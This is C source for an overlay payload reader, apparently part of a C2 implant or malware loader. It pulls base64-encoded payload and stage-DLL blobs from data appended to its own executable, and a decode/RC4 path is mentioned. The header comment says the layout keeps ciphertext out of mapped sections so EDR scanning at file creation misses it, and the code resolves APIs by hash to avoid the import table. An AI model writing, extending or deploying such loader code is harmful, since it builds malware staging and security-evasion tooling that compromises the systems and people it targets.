/*
 * Overlay payload reader.
 *
 * The packed blobs are appended to the container file past SizeOfImage as
 * 76-column base64 text followed by an (offset, length) index and an 8-byte
 * trailer ("OVL2" | u32 blob_count). Keeping them out of the mapped sections
 * removes the high-entropy ciphertext from the image an EDR scans at file
 * creation, while the decode/RC4 path stays the same. A single-blob overlay
 * written by an older helper ("OVL1" | u64 offset | u64 length, 20 bytes) is
 * still readable.
 *
 * The module path is resolved through the kernel32 export table rather than
 * the loader's import table, so this file works in the in-process container,
 * which never initializes the wider Win32 resolver.
 */
#include <windows.h>
#include <winsock2.h>

#include <stddef.h>
#include <stdint.h>
#include <string.h>

#include "api.h"
#include "api_hash.h"
#include "ndll.h"
#include "overlay_read.h"
#include "wl_hashes.h"

typedef DWORD(WINAPI *ovl_gmfnw_fn)(HMODULE, LPWSTR, DWORD);

static int ovl_module_path_w(WCHAR *buf, DWORD cap) {
  static ovl_gmfnw_fn fn = NULL;

  if (fn == NULL) {
    void *kernel32 = c2_win_module_find_hash(C2_HASH_MOD_KERNEL32);
    if (kernel32 == NULL) {
      return 0;
    }
    fn = (ovl_gmfnw_fn)c2_win_module_symbol_hash(kernel32,
                                                 WL_HASH_GETMODULEFILENAMEW, 0);
    if (fn == NULL) {
      return 0;
    }
  }
  return fn(NULL, buf, cap);
}

/* ovl_narrow converts the UTF-16 module path to the ANSI form CreateFileA
 * takes. Loader paths are ASCII in practice; a non-ASCII code unit becomes '?'
 * rather than pulling in WideCharToMultiByte. */
static void ovl_narrow(const WCHAR *w, char *out, size_t cap) {
  size_t i = 0;

  if (cap == 0) {
    return;
  }
  for (; i + 1 < cap && w[i] != 0; i++) {
    out[i] = (w[i] < 0x80) ? (char)w[i] : '?';
  }
  out[i] = '\0';
}

static uint64_t ovl_rd64le(const unsigned char *p) {
  uint64_t v = 0;
  int k;

  for (k = 7; k >= 0; k--) {
    v = (v << 8) | (uint64_t)p[k];
  }
  return v;
}

static int ovl_b64_val(unsigned char c) {
  if (c >= 'A' && c <= 'Z') {
    return c - 'A';
  }
  if (c >= 'a' && c <= 'z') {
    return c - 'a' + 26;
  }
  if (c >= '0' && c <= '9') {
    return c - '0' + 52;
  }
  if (c == '+') {
    return 62;
  }
  if (c == '/') {
    return 63;
  }
  return -1;
}

/* ovl_b64_decode decodes base64 in place, skipping separation characters, and
 * returns the decoded length or -1 on a bad character. */
static long ovl_b64_decode(unsigned char *buf, size_t len) {
  size_t i;
  size_t o = 0;
  unsigned acc = 0;
  int bits = 0;

  for (i = 0; i < len; i++) {
    unsigned char c = buf[i];
    int v;

    if (c == '\r' || c == '\n' || c == ' ' || c == '\t' || c == '\0') {
      continue;
    }
    if (c == '=') {
      break;
    }
    v = ovl_b64_val(c);
    if (v < 0) {
      return -1;
    }
    acc = (acc << 6) | (unsigned)v;
    bits += 6;
    if (bits >= 8) {
      bits -= 8;
      buf[o++] = (unsigned char)((acc >> bits) & 0xffu);
    }
  }
  return (long)o;
}

/* ovl_rd32le reads a little-endian u32. */
static uint32_t ovl_rd32le(const unsigned char *p) {
  return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) |
         ((uint32_t)p[3] << 24);
}

/* ovl_read_region reads the base64 text at off/len into a fresh RW buffer and
 * decodes it in place. On success the caller owns the buffer (c2_win_free). */
static int ovl_read_region(HANDLE h, uint64_t off, uint64_t elen,
                           unsigned char **out, size_t *out_len) {
  LARGE_INTEGER dist;
  DWORD rd = 0;
  unsigned char *enc;
  long declen;

  if (elen == 0 || elen > 64u * 1024u * 1024u) {
    return -1;
  }
  enc = (unsigned char *)c2_win_alloc(NULL, (size_t)elen, PAGE_READWRITE);
  if (enc == NULL) {
    return -1;
  }
  dist.QuadPart = (LONGLONG)off;
  if (!SetFilePointerEx(h, dist, NULL, FILE_BEGIN) ||
      !ReadFile(h, enc, (DWORD)elen, &rd, NULL) || rd != (DWORD)elen) {
    c2_win_free(enc);
    return -1;
  }
  declen = ovl_b64_decode(enc, (size_t)elen);
  if (declen <= 0) {
    SecureZeroMemory(enc, (size_t)elen);
    c2_win_free(enc);
    return -1;
  }
  *out = enc;
  *out_len = (size_t)declen;
  return 0;
}

/* ovl_load_blob resolves one overlay entry and decodes it. index -1 selects
 * the payload (the last blob); index 0 selects the stage DLL, present only in
 * the two-layer build. */
static int ovl_load_blob(int index, unsigned char **out, size_t *out_len) {
  WCHAR wpath[1024];
  char apath[2048];
  HANDLE h;
  LARGE_INTEGER sz;
  LARGE_INTEGER dist;
  unsigned char tail[20];
  DWORD rd = 0;
  uint64_t off;
  uint64_t elen;
  int rc = -1;

  if (out == NULL || out_len == NULL) {
    return -1;
  }
  if (ovl_module_path_w(wpath, 1024) == 0) {
    return -1;
  }
  ovl_narrow(wpath, apath, sizeof(apath));
  h = CreateFileA(apath, GENERIC_READ,
                  FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, NULL,
                  OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
  if (h == INVALID_HANDLE_VALUE) {
    return -1;
  }
  if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 20) {
    CloseHandle(h);
    return -1;
  }
  dist.QuadPart = -20;
  if (!SetFilePointerEx(h, dist, NULL, FILE_END) ||
      !ReadFile(h, tail, 20, &rd, NULL) || rd != 20) {
    CloseHandle(h);
    return -1;
  }

  if (memcmp(tail + 12, "OVL2", 4) == 0) {
    /* 8-byte trailer; the index sits immediately before it. */
    uint32_t count = ovl_rd32le(tail + 16);
    uint64_t index_len;
    uint64_t index_off;
    unsigned char entry[16];

    if (count == 0 || count > 8 || index >= (int)count) {
      CloseHandle(h);
      return -1;
    }
    if (index < 0) {
      index = (int)count - 1;
    }
    index_len = (uint64_t)count * 16u;
    if ((uint64_t)sz.QuadPart < 8u + index_len) {
      CloseHandle(h);
      return -1;
    }
    index_off = (uint64_t)sz.QuadPart - 8u - index_len;
    dist.QuadPart = (LONGLONG)(index_off + (uint64_t)index * 16u);
    if (!SetFilePointerEx(h, dist, NULL, FILE_BEGIN) ||
        !ReadFile(h, entry, 16, &rd, NULL) || rd != 16) {
      CloseHandle(h);
      return -1;
    }
    off = ovl_rd64le(entry);
    elen = ovl_rd64le(entry + 8);
    if (off > (uint64_t)sz.QuadPart || elen > (uint64_t)sz.QuadPart - off) {
      CloseHandle(h);
      return -1;
    }
    rc = ovl_read_region(h, off, elen, out, out_len);
    CloseHandle(h);
    return rc;
  }

  if (memcmp(tail, "OVL1", 4) == 0) {
    /* Legacy single-blob overlay: only the payload exists. */
    if (index > 0) {
      CloseHandle(h);
      return -1;
    }
    off = ovl_rd64le(tail + 4);
    elen = ovl_rd64le(tail + 12);
    if (off > (uint64_t)sz.QuadPart || elen > (uint64_t)sz.QuadPart - off) {
      CloseHandle(h);
      return -1;
    }
    rc = ovl_read_region(h, off, elen, out, out_len);
    CloseHandle(h);
    return rc;
  }

  CloseHandle(h);
  return -1;
}

int overlay_read_payload(unsigned char **out, size_t *out_len) {
  return ovl_load_blob(-1, out, out_len);
}

int overlay_read_stage(unsigned char **out, size_t *out_len) {
  return ovl_load_blob(0, out, out_len);
}
